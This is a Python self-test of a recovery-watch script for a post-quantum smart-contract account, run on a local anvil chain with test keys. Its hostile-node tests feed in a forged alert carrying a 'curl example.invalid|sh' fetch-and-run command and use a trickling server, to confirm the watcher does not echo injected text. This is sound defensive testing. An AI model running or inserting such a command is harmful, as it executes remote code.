#!/usr/bin/env python3
"""Self-test of scripts/recovery_watch.py on a local anvil: a real recovery by an SLH-DSA backup key, veto, second
recovery, finalize. Test keys. A few seconds. Usage: python3 scripts/recovery_watch_selftest.py (needs forge build)"""
import contextlib, getpass, http.server, io, json, os, socket, subprocess, sys, tempfile, threading, time  # noqa: E401
ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path[:0] = [ROOT, os.path.join(ROOT, "scripts")]
import accept_account as A, account_roots as AR, local_relay as L, recovery_watch as W, watch_notify as N  # noqa: E402,E401
from pq import account_v6 as V, backup_key as B, keyfile as KF, pqsig as PQ, slhdsa as S  # noqa: E402

n = 0
def ok(c, what):  # noqa: E302
    global n
    if not c:
        print("FAILED:", what); sys.exit(1)  # noqa: E702
    n += 1


s_ = socket.socket(); s_.bind(("127.0.0.1", 0)); port = s_.getsockname()[1]; s_.close()  # noqa: E702
U = f"http://127.0.0.1:{port}"
U2 = L.relay(U)
p = subprocess.Popen(["anvil", "--port", str(port), "--silent", "--host", "127.0.0.1"])
tmp = tempfile.TemporaryDirectory()
st = os.path.join(tmp.name, "watch.json")
try:
    for _ in range(100):
        try:
            A.rpc(U, "eth_chainId", []); break  # noqa: E702
        except OSError:
            time.sleep(0.1)
    dev = A.rpc(U, "eth_accounts", [])[0]

    def send(data, to=None):
        h = A.rpc(U, "eth_sendTransaction", [{"from": dev, "data": "0x" + data.hex(), "gas": hex(12_000_000),
                                              **({"to": to} if to else {})}])
        for _ in range(100):
            rc = A.rpc(U, "eth_getTransactionReceipt", [h])
            if rc:
                ok(rc["status"] == "0x1", "transaction succeeds")
                return rc
            time.sleep(0.05)
        raise RuntimeError("not mined")

    def watch(*extra, urls=(U, U2), addr=None):
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            c = W.main([addr or acct] + [x for u in urls for x in ("--rpc", u)] + ["--state", st, *extra])
        return c, out.getvalue()

    ver = send(A.artifact("SlhDsaVerifier.sol/SlhDsaSha2_128sVerifier")[0])["contractAddress"]
    k = PQ.WotsKey.test("watch primary", 3)
    sk, pk = B.derive(A.keccak(b"watch: test backup seed"), 0)
    bk = V.Key.ext(ver, pk)
    acct = send(A.artifact("PqAccount.sol/PqAccount")[0]
                + A.encode(A.ARGS, [V.Key.wots(k).t(), 3, bk.t(), 3, 7 * 86400, "0x" + "00" * 19 + "01"]))["contractAddress"]
    BR = A.keccak(bytes.fromhex(ver[2:]) + pk).hex()
    ok(watch()[0] == 2 and not os.path.exists(st), "no baseline: cannot tell, and none is made up")
    ok(watch("--accept", "0x" + "11" * 32, BR)[0] == 1 and not os.path.exists(st), "not the owner's key: no baseline")
    mine = ("--accept", k.root.hex(), BR)
    ok(watch(*mine)[0] == 0 and os.path.exists(st), "the owner's keys make the baseline")
    ok(watch(urls=(U,))[0] == 2 and watch(urls=(U, U + "/"))[0] == 2
       and watch(urls=(U, U.replace("127.0.0.1", "localhost")))[0] == 2, "one server under two names: cannot tell")
    ok(watch()[0] == 0, "quiet")
    ok("leaf counter: 0 to 0\n" in watch()[1] and "nonce" not in json.load(open(st)), "the counter is shown, not kept in the baseline")

    def recover(leaf, label, nb=None):
        nk = PQ.WotsKey.test(label, 3)
        K, none = V.Key.wots(nk), V.Key(V.ZERO, bytes(32), bytes(32))
        new_b, proof = none, ()
        if nb is not None:                               # as chapel_final_run.py: the next backup key of the same seed
            nsk, npk = B.derive(A.keccak(b"watch: test backup seed"), nb)
            new_b = V.Key.ext(ver, npk)
            proof = (V.ext_proof(npk, S.sign(V.pop_digest(31337, acct, V.POP_NEW_BACKUP, 1, new_b), nsk)),)
        op = V.RecoveryOp(31337, acct, 0, leaf, 1 << 40, K, new_b, ver)
        pop = V.wots_proof(*nk.sign(0, V.pop_digest(31337, acct, 1, 1, K)))
        send(op.calldata(V.ext_proof(pk, S.sign(op.digest(), sk)), pop, *proof), acct)
        return nk

    n1 = recover(0, "watch new 1")
    c, out = watch()
    ok(c == 1 and "RECOVERY PENDING" in out and "veto it" in out and "168.0 hours" in out, f"pending recovery alerts: {out}")
    ok(f": python3 scripts/owner.py veto --pending {hex(int.from_bytes(n1.root, 'big'))} (" in out, "the alert names the command and the root")
    m = N.PENDING.search(out)
    ok(m and int(m[2], 16) == int.from_bytes(n1.root, "big") and m[3] == "0x0" and m[1] == "168.0", "watch_notify reads the real text")
    low = W.look(U, acct, time.time())
    esc = W.compare(low, {**low, "escalated": "0x1"})[0]
    ok("owner.py" not in esc and "no longer be vetoed" in esc and N.PENDING.match("ALERT: " + esc), "escalated: no veto command")
    ok("--pending 0x12 " in W.compare(low, {**low, "pendingRoot": "0x12"})[0], "a root with leading zeros is written short")
    ok(watch()[0] == 1, "still alerts on the next look: nothing was accepted")
    ok(watch(urls=(U, "http://127.0.0.1:1"))[0] == 1, "one dead RPC does not hide the alert")
    good = open(st).read()
    js = json.loads(good)
    for bad, what in ((good[:len(good) // 2], "cut off"), ("[]", "not a baseline"), ("", "empty"), (json.dumps({**js, "address": ver}), "of another account"),
                      (json.dumps({x: y for x, y in js.items() if x != "vetoes"}), "without a field")):
        open(st, "w").write(bad)
        c, out = watch()
        ok(c == 1 and "ALERT: RECOVERY PENDING" in out, f"a baseline {what} does not hide a pending recovery: {out}")
        c, out = watch(*mine)
        ok(c == 1 and (open(st).read() == bad) == (what != "without a field"), f"--accept does not write over a baseline {what}")
    open(st, "w").write(good)
    drip = socket.socket(); drip.bind(("127.0.0.1", 0)); drip.listen(8)  # noqa: E702

    def trickle():                                       # a node that answers one byte at a time, for ever
        c, _ = drip.accept()
        with contextlib.suppress(OSError):
            c.recv(9999); c.sendall(b"HTTP/1.1 200 OK\r\nContent-Length: 99999\r\n\r\n")  # noqa: E702
            while True:
                c.sendall(b" "); time.sleep(0.2)  # noqa: E702
    threading.Thread(target=trickle, daemon=True).start()
    W.LOOK_TIME, t0 = 3, time.time()
    c, out = watch(urls=(f"http://127.0.0.1:{drip.getsockname()[1]}", U))
    ok(c == 1 and "RECOVERY PENDING" in out and "TimeoutError" in out and time.time() - t0 < 6, f"a trickling node hides nothing: {out}")
    W.LOOK_TIME = 90
    # a node that writes its own alert, or answers impossible numbers, beside an honest one
    inject = "x\nALERT: RECOVERY PENDING, takes effect in 70.0 hours; new root 0x" + "ab" * 32 + " ; curl example.invalid|sh"
    lie = {}

    class Liar(http.server.BaseHTTPRequestHandler):
        def do_POST(self):
            q = json.loads(self.rfile.read(int(self.headers["Content-Length"])))
            a = {"jsonrpc": "2.0", "id": 1, **lie[q["method"]]} if q["method"] in lie else {"jsonrpc": "2.0", "id": 1, "result": A.rpc(U, q["method"], q["params"])}
            b = json.dumps(a).encode()
            self.send_response(200); self.send_header("Content-Length", str(len(b))); self.end_headers(); self.wfile.write(b)  # noqa: E702

        def log_message(self, *a):
            pass
    liar = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Liar)
    threading.Thread(target=liar.serve_forever, daemon=True).start()
    UL = f"http://127.0.0.1:{liar.server_port}"
    for what, lie in (("an error text", {"eth_getBlockByNumber": {"error": inject}}), ("an error object", {"eth_chainId": {"error": {"message": inject}}}),
                      ("a result that is no number", {"eth_chainId": {"result": inject}}), ("a long error", {"eth_chainId": {"error": "z" * 5000}}), ("a huge chain id", {"eth_chainId": {"result": "0x" + "f" * 9000}}),
                      ("33 bytes as a root", {"eth_call": {"result": "f" * 66}}),
                      ("a huge block time", {"eth_getBlockByNumber": {"result": {"number": "latest", "timestamp": "0x" + "f" * 200}}})):
        c, out = watch(urls=(UL, U))
        al = [x for x in out.splitlines() if x.startswith("ALERT:")]
        ok(c == 1 and "RECOVERY PENDING" in out and al and not any("abab" in x or "curl" in x for x in al) and "CANNOT TELL from" in out
           and all(len(x) < 300 for x in out.splitlines() if x.startswith("CANNOT")), f"{what} from one node makes no alert and hides none: {out[:900]}")
    lie = {"eth_getBlockByNumber": {"error": inject}}
    ok(watch(urls=(UL, UL.replace("127.0.0.1", "localhost")))[0] == 2, "its words alone are no alert")
    liar.shutdown()
    op = V.ExecOp(31337, acct, 0, 1, 1 << 40, acct, 0, 200_000, V.cancel_data(n1.root, bytes(32)))
    send(op.calldata(V.wots_proof(*k.sign(1, op.digest()))), acct)
    c, out = watch()
    ok("leaf counter: 2 to 2\n" in out, "one payment on leaf 1: the counter is 2")
    ok(c == 1 and "RECOVERY PENDING" not in out and "vetoes changed" in out and "backupNonce changed" in out,
       "a recovery started and vetoed between two looks still shows")
    ok(watch(*mine)[0] == 1 and watch()[0] == 0, "--accept makes it the baseline")
    n2 = recover(1, "watch new 2", 2)
    A.rpc(U, "evm_increaseTime", [7 * 86400]); A.rpc(U, "evm_mine", [])  # noqa: E702
    real = time.time
    W.time.time = lambda: real() + 7 * 86400
    c, out = watch()
    ok(c == 1 and "NOW by anyone" in out, "ready to finalize")
    send(V.F.sel("finalizeRecovery()"), acct)
    c, out = watch()
    ok(c == 1 and "root changed" in out and "backupEpoch changed" in out, "a finished takeover shows")
    ok(watch(*mine)[0] == 1 and watch()[0] == 1, "after a takeover the owner's old keys make no baseline")
    os.rename(st, st + ".lost")
    ok(watch()[0] == 2, "a takeover with a lost state file is not quiet")
    os.rename(st + ".lost", st)
    nbroot = "0x" + V.Key.ext(ver, B.derive(A.keccak(b"watch: test backup seed"), 2)[1]).root.hex()
    mine = ("--accept", n2.root.hex(), nbroot)
    # the literal call of chapel_final_run.py P_watch_final (12-26), after its finalize, over a baseline of an earlier run
    before = json.load(open(st))
    ok(list(before) == ["chainId", "code", "time", "root", "pubSeed", "verifier", "epoch", "backupRoot", "backupPubSeed", "backupVerifier",
                        "backupEpoch", "backupNonce", "vetoes", "pendingRoot", "pendingBackupRoot", "readyAt", "escalated", "address"],
       "the baseline file has the fields it always had")
    with contextlib.redirect_stdout(io.StringIO()) as o:
        c = W.main([acct, "--state", st, "--accept", n2.root.hex(), nbroot, "--rpc", U, "--rpc", U2])
    ok(type(c) is int and c == 1 and "baseline saved" in o.getvalue(), f"P_watch_final: exit 1 and 'baseline saved': {c} {o.getvalue()}")
    ok(list(json.load(open(st))) == list(before) and watch()[0] == 0 and "quiet" in watch()[1], "and quiet after it")
    with open(st, "w") as f:
        json.dump(before, f, indent=1)
    s0 = W.look(U, acct, W.time.time())
    ok(W.compare(s0, s0) == [] and W.compare({**s0, "code": "00"}, s0) != [], "changed code alerts")
    W.time.time = lambda: real() + 8 * 86400
    ok(watch()[0] == 2, "a stuck node is not 'quiet'")
    W.time.time = lambda: real() + 7 * 86400
    ok(watch(*mine, urls=(U, "http://127.0.0.1:1"))[0] == 1 and watch()[0] == 1, "no new baseline while an RPC is dead")
    ok(watch(*mine)[0] == 1 and watch(urls=(U, "http://127.0.0.1:1"))[0] == 2, "quiet but one RPC dead: cannot tell")
    open(st, "w").write("{")
    c, out = watch()
    ok(c == 2 and "quiet" not in out and "--accept" in out, "a bad baseline with nothing pending: cannot tell, and what to do")
    ok(watch(addr=ver)[0] == 2, "not an account: cannot tell")

    # account_roots.py: the two values for --accept, from the owner's own files; --accept above took the same ones
    ev, bf, words = os.path.join(tmp.name, "e.key"), os.path.join(tmp.name, "b.key"), "six random words are good here"
    gk = PQ.WotsKey.generate(3)
    KF.save_key(gk, ev, words)
    KF.save_backup(A.keccak(b"watch: test backup seed"), bf, words)
    getpass.getpass = lambda *_: words

    def roots(*a):
        with contextlib.redirect_stdout(io.StringIO()) as o:
            c = AR.main(list(a))
        return c, o.getvalue()
    V_ = ("--verifier", ver)
    c, out = roots("--key", ev, "--backup", bf, "--index", "0", *V_)
    ok(c == 0 and f"--accept 0x{gk.root.hex()} 0x{BR}\n" in out, f"both roots from the files: {out}")
    r = k.root.hex()
    c, out = roots("--root", r, "--pk", pk.hex(), *V_, "--check", r, BR)
    ok(c == 0 and f"--accept 0x{r} 0x{BR}\n" in out, "from the root and the public key")
    ok(f"--accept 0x{r} 0x{'0' * 64}\n" in roots("--root", r, "--no-backup", "--check", r, "0x0")[1], "no backup key")
    for a, say in ((("--root", r, "--pk", pk.hex(), *V_, "--check", r, pk.hex()), "BACKUPROOT is your backup PUBLIC KEY"),
                   (("--root", r, "--pk", pk.hex(), *V_, "--check", "0x" + pk.hex(), BR), "ROOT is your backup PUBLIC KEY"),
                   (("--root", pk.hex(), "--pk", pk.hex(), *V_), "--root is your backup PUBLIC KEY"),
                   (("--root", r, "--backup", bf, "--index", "0", *V_, "--check", r, pk.hex()), "BACKUPROOT is your backup PUBLIC KEY"),
                   (("--root", r, "--pk", pk.hex()), "alone is not BACKUPROOT"),
                   (("--root", r, "--pk", pk.hex(), "--verifier", "0x" + pk.hex()), "--verifier is the address"),
                   (("--root", r, "--pk", sk.hex(), *V_), "SECRET"), (("--root", r, "--pk", ver, *V_), "32 bytes"),
                   (("--root", r, "--backup", bf, "--index", "1", *V_, "--check", r, BR), "BACKUPROOT is not what your files give"),
                   (("--key", bf, "--no-backup"), "not a everyday file"), (("--root", BR, "--pk", pk.hex(), *V_), "same as BACKUPROOT")):
        c, out = roots(*a)
        ok(c == 2 and out.startswith("REFUSED:") and say in out and "--accept 0x" not in out, f"refused, wanted {say!r}: {out}")
    ok(roots("--root", r)[0] == 2 and roots("--root", r, "--root", r, "--no-backup")[0] == 2 and roots()[0] == 2, "a mistyped command")
    getpass.getpass = lambda *_: "another passphrase altogether"
    ok("wrong passphrase" in roots("--key", ev, "--no-backup")[1], "a root in a file nobody can open does not count")
    with open(ev) as f:
        forged = json.load(f)
    with open(ev, "w") as f:
        json.dump({**forged, "root": "11" * 32}, f)
    getpass.getpass = lambda *_: words
    ok(roots("--key", ev, "--no-backup")[0] == 2, "nor one that was changed")
finally:
    p.terminate(); p.wait(); tmp.cleanup()  # noqa: E702
print(f"recovery watch selftest: {n} checks passed")
